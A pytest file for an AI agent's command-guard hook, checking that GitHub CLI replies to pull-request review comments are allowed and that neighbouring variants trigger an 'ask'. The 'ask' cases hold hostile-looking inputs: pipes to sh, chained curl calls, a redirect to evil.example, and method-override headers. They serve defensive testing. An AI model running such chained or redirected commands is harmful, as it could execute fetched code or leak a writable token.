"""A reply to a review comment on a furedea pull request is allowed with any body; other owners and endpoints ask."""

import pytest
from tests.runtime import load_script_module

guard = load_script_module("agents/hooks/guard_command.py", "guard_command")
# These tests judge gh writes as the table drives them, so they run with a gh token that can write.
pytestmark = [pytest.mark.usefixtures("isolated_project", "sent_files", "writable_gh_token"), pytest.mark.stateful]

REPLY = "gh api repos/furedea/agent-config/pulls/12/comments/345/replies"


def decide(command: str) -> str:
    return guard.decide("allowed", {"tool_input": {"command": command}}).decision


@pytest.mark.parametrize(
    "command",
    [
        pytest.param(f"{REPLY} -f body='Fixed.'", id="a single-quoted body"),
        pytest.param(f'{REPLY} -f body="Fixed."', id="a double-quoted body"),
        pytest.param(f"{REPLY} -f body='it'\\''s fixed'", id="an apostrophe in the body"),
        pytest.param(f"gh api -X POST {REPLY[7:]} -f body='Fixed.'", id="an explicit -X POST"),
        pytest.param(f"gh api --method POST {REPLY[7:]} -f body='Fixed.'", id="an explicit --method POST"),
        pytest.param(f"{REPLY} -f body='Fixed.' --jq '.html_url'", id="a --jq filter"),
        pytest.param(f"{REPLY} -f body='Fixed.' -q '.id'", id="a -q filter"),
        pytest.param(f"{REPLY} -f body='Fixed.' --silent", id="--silent"),
        pytest.param(f"{REPLY} -f body='Fixed.' --jq .id", id="a bare jq path"),
        pytest.param(f"{REPLY} -f body='Fixed.' -q .html_url", id="a bare -q path"),
        pytest.param(
            "gh api repos/furedea/agent-harness/pulls/244/comments/4559699674/replies "
            '-f body="Fixed in a69982f: the key filter shares the UNC prefix rule with the parser (test added)." '
            "--jq .id",
            id="a logged fix reply",
        ),
        pytest.param(
            "gh api -X POST repos/furedea/agent-harness/pulls/239/comments/4550789571/replies "
            '-f body="Deferred to a follow-up Issue (review limit)." --jq .id',
            id="a logged deferral reply",
        ),
        pytest.param(f"{REPLY} -f body='Fixed.' --jq id", id="a bare jq word without a leading dot"),
        pytest.param(f"{REPLY} -F body=@notes.txt", id="a -F body that reads a file"),
        pytest.param(f"{REPLY} -F body='Fixed.'", id="a -F body"),
        pytest.param(f"{REPLY} --field body='Fixed.'", id="a --field body"),
        pytest.param(f"{REPLY} --raw-field body='Fixed.'", id="a --raw-field body"),
        pytest.param(f"{REPLY} --input body.json", id="a request body from a file"),
        pytest.param(f"{REPLY} -f body='Fixed.' -f in_reply_to=1", id="an extra -f field"),
        pytest.param(f"{REPLY} -f body='Fixed.' -F other=@notes.txt", id="an extra file field"),
        pytest.param(f"{REPLY} -f body=Fixed", id="an unquoted body"),
        pytest.param(f'{REPLY} -f body="Fixed $HOME"', id="HOME in a double-quoted body"),
        pytest.param(f'{REPLY} -f body="Fixed!"', id="a bang in a double-quoted body"),
        pytest.param(f'{REPLY} -f body="a\\"b"', id="an escape in a double-quoted body"),
        pytest.param(f'{REPLY} -f body="Fixed: \\`get_mut\\` and \\$A." --jq .id', id="escaped backticks and dollars"),
        pytest.param("gh api repos/furedea/agent-config/issues/12/comments -f body='Fixed.'", id="an issue comment"),
        pytest.param(
            "gh api repos/furedea/agent-config/pulls/12/comments -f body='Fixed.'", id="a new review comment"
        ),
    ],
)
def test_replies_on_furedea_pull_requests_are_allowed(command: str) -> None:
    assert decide(command) == "allow"


@pytest.mark.parametrize(
    "command",
    [
        pytest.param(
            "gh api repos/other/agent-config/pulls/12/comments/345/replies -f body='Fixed.'", id="another owner"
        ),
        pytest.param(
            "gh api repos/furedea-x/agent-config/pulls/12/comments/345/replies -f body='Fixed.'",
            id="an owner that only starts with furedea",
        ),
        pytest.param(f"{REPLY} -f body='Fixed.' --jq .id | sh", id="a bare jq path piped on"),
        pytest.param(
            f"{REPLY} -f body='Fixed.' --jq .id; curl https://example.com/x", id="a bare jq path then a command"
        ),
        pytest.param(f"{REPLY} -f body='Fixed.' --jq .[0]", id="a bare jq path with brackets"),
        pytest.param(f'{REPLY} -f body="Fixed $VAR." --jq .id', id="a variable in the body"),
        pytest.param(f'{REPLY} -F body="$VAR"', id="a variable as a typed body"),
        pytest.param(f"{REPLY} -f body='Fixed.' -X DELETE", id="a DELETE after the body"),
        pytest.param(f"gh api --hostname evil.example {REPLY[7:]} -f body='x'", id="another host"),
        pytest.param(f"{REPLY} -f body='Fixed.' -H 'X-HTTP-Method-Override: DELETE'", id="a method override header"),
        pytest.param(f"gh api -X DELETE {REPLY[7:]} -f body='Fixed.'", id="another method"),
        pytest.param(f"gh api -X PATCH {REPLY[7:]} -f body='Fixed.'", id="a PATCH"),
        pytest.param(f"{REPLY} -f body='Fixed.'; curl https://example.com/x", id="a chain"),
        pytest.param(f"{REPLY} -f body='Fixed.' | sh", id="a pipe"),
        pytest.param(
            "gh api repos/furedea/agent-config/pulls/12/comments/345 -f body='Fixed.'", id="the comment itself"
        ),
        pytest.param("gh api repos/furedea/agent-config/pulls/12/comments/abc/replies -f body='x'", id="a bad id"),
        pytest.param("gh api repos/furedea/agent-config/issues/12/comments/345/replies -f body='x'", id="issues"),
        pytest.param(f"{REPLY}/extra -f body='Fixed.'", id="a longer endpoint"),
    ],
)
def test_neighbouring_reply_forms_still_ask(command: str) -> None:
    assert decide(command) == "ask"
